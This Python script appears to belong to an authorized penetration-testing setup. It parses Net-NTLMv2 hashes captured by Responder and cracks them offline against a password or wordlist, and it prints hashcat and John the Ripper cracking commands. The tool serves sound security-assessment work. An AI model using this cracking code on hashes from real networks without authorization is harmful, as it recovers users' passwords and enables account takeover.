#!/usr/bin/env python3
"""Verify / crack a captured Net-NTLMv2 hash from the fake-victim test.

AUTHORIZED USE ONLY.

After `fake_victim.py` triggers a capture, Responder logs a Net-NTLMv2 hash in
the form:

    USERNAME::DOMAIN:ServerChallenge:NTProofStr:blob

This tool recomputes the NTProofStr from a candidate password (or each word in a
wordlist) and tells you whether it matches -- i.e. it recovers the password and
proves the whole poison -> capture -> crack pipeline works. It also prints
ready-to-run hashcat and John the Ripper commands for the same hash.

Everything is local and offline; no credential leaves the machine. Only test
hashes you captured on a network you are authorized to assess.

Standard library only; reuses the crypto from fake_victim.py.
"""

import argparse
import hashlib
import hmac
import sys

from fake_victim import _nt_hash, _ntlmv2_hash


def parse_netntlmv2(line: str):
    """Parse 'user::domain:challenge:ntproof:blob' into its components."""
    line = line.strip()
    parts = line.split(":")
    if len(parts) != 6 or parts[1] != "":
        raise ValueError(
            "not a Net-NTLMv2 hash (expected user::domain:challenge:proof:blob)")
    user, _empty, domain, challenge, ntproof, blob = parts
    try:
        chal = bytes.fromhex(challenge)
        proof = bytes.fromhex(ntproof)
        blob_b = bytes.fromhex(blob)
    except ValueError as exc:
        raise ValueError(f"hex field is malformed: {exc}") from exc
    return user, domain, chal, proof, blob_b


def ntproof_for(password, user, domain, challenge, blob):
    """Recompute the NTProofStr for a candidate password."""
    v2 = _ntlmv2_hash(_nt_hash(password), user, domain)
    return hmac.new(v2, challenge + blob, hashlib.md5).digest()


def try_password(h, password):
    user, domain, challenge, proof, blob = h
    return hmac.compare_digest(
        ntproof_for(password, user, domain, challenge, blob), proof)


def main(argv=None):
    p = argparse.ArgumentParser(
        description="Verify / crack a captured Net-NTLMv2 hash (authorized "
                    "use only).")
    src = p.add_mutually_exclusive_group(required=True)
    src.add_argument("hash", nargs="?", help="the Net-NTLMv2 hash string")
    src.add_argument("-f", "--file",
                     help="read the first Net-NTLMv2 hash from this file "
                          "(e.g. a Responder log)")
    guess = p.add_mutually_exclusive_group()
    guess.add_argument("-w", "--password",
                       help="single candidate password to test")
    guess.add_argument("-W", "--wordlist",
                       help="file of candidate passwords, one per line")
    p.add_argument("--commands", action="store_true",
                   help="also print hashcat / John commands for this hash")
    args = p.parse_args(argv)

    # Resolve the hash string
    raw = args.hash
    if args.file:
        with open(args.file, "r", encoding="utf-8", errors="replace") as fh:
            for ln in fh:
                s = ln.strip()
                if "::" in s and s.count(":") == 5:
                    raw = s
                    break
        if not raw:
            print("no Net-NTLMv2 hash found in file", file=sys.stderr)
            return 2

    try:
        h = parse_netntlmv2(raw)
    except ValueError as exc:
        print(f"error: {exc}", file=sys.stderr)
        return 2

    user, domain, challenge, _proof, _blob = h
    print(f"user     : {user}")
    print(f"domain   : {domain}")
    print(f"challenge: {challenge.hex()}")

    if args.commands:
        print("\n--- cracking commands ---")
        print("hashcat -m 5600 captured.txt wordlist.txt")
        print("john --format=netntlmv2 captured.txt")
        print("(put the hash line in captured.txt)")

    found = None
    if args.password:
        if try_password(h, args.password):
            found = args.password
    elif args.wordlist:
        with open(args.wordlist, "r", encoding="utf-8",
                  errors="replace") as fh:
            for ln in fh:
                cand = ln.rstrip("\r\n")
                if try_password(h, cand):
                    found = cand
                    break
    else:
        print("\nno candidate given; pass -w PASSWORD or -W wordlist to crack.")
        return 0

    if found is not None:
        print(f"\n[+] MATCH -- password is: {found!r}")
        return 0
    print("\n[-] no match (hash is valid but the candidate(s) were wrong)")
    return 1


if __name__ == "__main__":
    sys.exit(main())
